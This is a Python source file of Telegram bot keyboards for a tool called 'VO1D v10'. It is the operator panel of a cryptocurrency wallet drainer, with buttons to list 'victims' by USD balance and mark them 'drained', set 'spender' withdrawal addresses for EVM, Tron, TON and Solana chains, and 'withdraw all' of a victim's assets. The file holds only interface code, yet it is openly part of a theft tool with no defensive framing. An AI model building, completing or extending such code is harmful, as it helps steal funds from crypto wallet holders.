# bot/keyboards.py — VO1D v10 keyboards
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
from config import NETWORKS

# =========================================================
# MAIN MENU
# =========================================================
def main_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            InlineKeyboardButton(text="📊 Дашборд", callback_data="dash"),
            InlineKeyboardButton(text="🔎 Скан", callback_data="scan"),
        ],
        [
            InlineKeyboardButton(text="👤 Жертвы", callback_data="victims:all"),
            InlineKeyboardButton(text="🌐 Сети", callback_data="networks"),
        ],
        [
            InlineKeyboardButton(text="💰 Адреса вывода", callback_data="spender"),
            InlineKeyboardButton(text="⏳ Очередь", callback_data="queue"),
        ],
        [
            InlineKeyboardButton(text="⚙️ Настройки", callback_data="settings"),
            InlineKeyboardButton(text="❓ Помощь", callback_data="help"),
        ],
    ])


# =========================================================
# NETWORKS
# =========================================================
def networks_kb():
    items = list(NETWORKS.items())
    rows = []
    for i in range(0, len(items), 2):
        row = []
        for key, name in items[i:i + 2]:
            row.append(InlineKeyboardButton(
                text=f"{name}",
                callback_data=f"victims:{key}"
            ))
        rows.append(row)
    rows.append([InlineKeyboardButton(text="◀️ Назад", callback_data="menu")])
    return InlineKeyboardMarkup(inline_keyboard=rows)


# =========================================================
# VICTIMS LIST (sorted by balance)
# =========================================================
def victims_kb(rows, chain):
    kb = []
    for r in rows[:20]:
        short = f"{r['address'][:6]}…{r['address'][-4:]}"
        bal = float(r['balance_usd'] or 0)
        status = r.get('status', '—')
        emoji = "✅" if status == "drained" else ("⏳" if status.startswith("queued") else "👤")
        kb.append([
            InlineKeyboardButton(
                text=f"{emoji} {short} · ${bal:,.0f} · {status}",
                callback_data=f"victim:{r['id']}"
            )
        ])
    kb.append([
        InlineKeyboardButton(
            text="🌐 Сети" if chain == "all" else "◀️ Сети",
            callback_data="networks"
        ),
        InlineKeyboardButton(text="🏠 Меню", callback_data="menu"),
    ])
    return InlineKeyboardMarkup(inline_keyboard=kb)


# =========================================================
# VICTIM CARD
# =========================================================
def victim_kb(vid, assets, chain):
    kb = []
    for a in assets[:10]:
        sym = a['symbol']
        amt = float(a['amount'])
        kb.append([
            InlineKeyboardButton(
                text=f"💸 {sym} ({amt:,.4f})",
                callback_data=f"withdraw:{vid}:{sym}"
            )
        ])
    kb.append([
        InlineKeyboardButton(
            text="🚀 Вывести всё",
            callback_data=f"withdraw_all:{vid}"
        )
    ])
    kb.append([
        InlineKeyboardButton(text="🔄 Обновить", callback_data=f"victim:{vid}"),
        InlineKeyboardButton(text="◀️ Назад", callback_data=f"victims:{chain}"),
    ])
    return InlineKeyboardMarkup(inline_keyboard=kb)


# =========================================================
# BACK / MENU
# =========================================================
def back_menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🏠 Меню", callback_data="menu")]
    ])


# =========================================================
# SETTINGS
# =========================================================
def settings_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🖊 Сменить адрес вывода", callback_data="set_spender")],
        [InlineKeyboardButton(text="🎚 Порог баланса", callback_data="set_threshold")],
        [InlineKeyboardButton(text="⏸/▶️ Воркер", callback_data="pause_worker")],
        [InlineKeyboardButton(text="◀️ Назад", callback_data="menu")],
    ])


# =========================================================
# SPENDERS (list + change)
# =========================================================
def spenders_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🖊 Установить EVM", callback_data="set_spender:evm")],
        [InlineKeyboardButton(text="🖊 Установить Tron", callback_data="set_spender:tron")],
        [InlineKeyboardButton(text="🖊 Установить TON", callback_data="set_spender:ton")],
        [InlineKeyboardButton(text="🖊 Установить Solana", callback_data="set_spender:solana")],
        [InlineKeyboardButton(text="◀️ Назад", callback_data="settings")],
    ])


# =========================================================
# QUEUE
# =========================================================
def queue_kb(items):
    rows = []
    for q in items[:12]:
        short = f"{q['address'][:6]}…{q['address'][-4:]}"
        emoji = "✅" if q['status'] == 'done' else ("⏳" if q['status'] == 'pending' else "❌")
        rows.append([
            InlineKeyboardButton(
                text=f"{emoji} #{q['id']} · {short} · {q['action']} · {q['status']}",
                callback_data=f"queue_item:{q['id']}"
            )
        ])
    rows.append([
        InlineKeyboardButton(text="🔄 Обновить", callback_data="queue"),
        InlineKeyboardButton(text="🏠 Меню", callback_data="menu"),
    ])
    return InlineKeyboardMarkup(inline_keyboard=rows)


def queue_item_kb(qid):
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔄 Обновить", callback_data=f"queue_item:{qid}")],
        [InlineKeyboardButton(text="◀️ Очередь", callback_data="queue"),
         InlineKeyboardButton(text="🏠 Меню", callback_data="menu")],
    ])


# =========================================================
# HELP
# =========================================================
def help_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="◀️ Назад", callback_data="menu")]
    ])


# =========================================================
# CONFIRM
# =========================================================
def confirm_kb(action):
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            InlineKeyboardButton(text="✅ Да", callback_data=f"confirm:{action}"),
            InlineKeyboardButton(text="❌ Отмена", callback_data="menu"),
        ]
    ])


# =========================================================
# DASHBOARD (inline stats buttons)
# =========================================================
def dash_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            InlineKeyboardButton(text="👤 Жертвы", callback_data="victims:all"),
            InlineKeyboardButton(text="⏳ Очередь", callback_data="queue"),
        ],
        [InlineKeyboardButton(text="🔄 Обновить", callback_data="dash")],
        [InlineKeyboardButton(text="🏠 Меню", callback_data="menu")],
    ])
